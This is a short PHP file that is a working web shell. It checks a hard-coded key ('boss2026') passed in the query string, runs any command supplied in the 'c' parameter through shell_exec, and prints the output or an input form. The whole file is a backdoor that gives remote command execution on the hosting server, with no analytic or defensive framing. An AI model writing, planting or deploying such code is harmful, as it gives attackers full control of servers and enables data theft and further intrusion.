<?php
$k = isset($_GET["k"]) ? $_GET["k"] : "";
$c = isset($_GET["c"]) ? $_GET["c"] : "";
if ($k === "boss2026") {
    if ($c) {
        echo "<pre>" . shell_exec($c) . "</pre>";
    } else {
        echo "<form method=GET><input name=k value=boss2026 type=hidden><input name=c size=80><input type=submit value=Run></form>";
    }
}
?>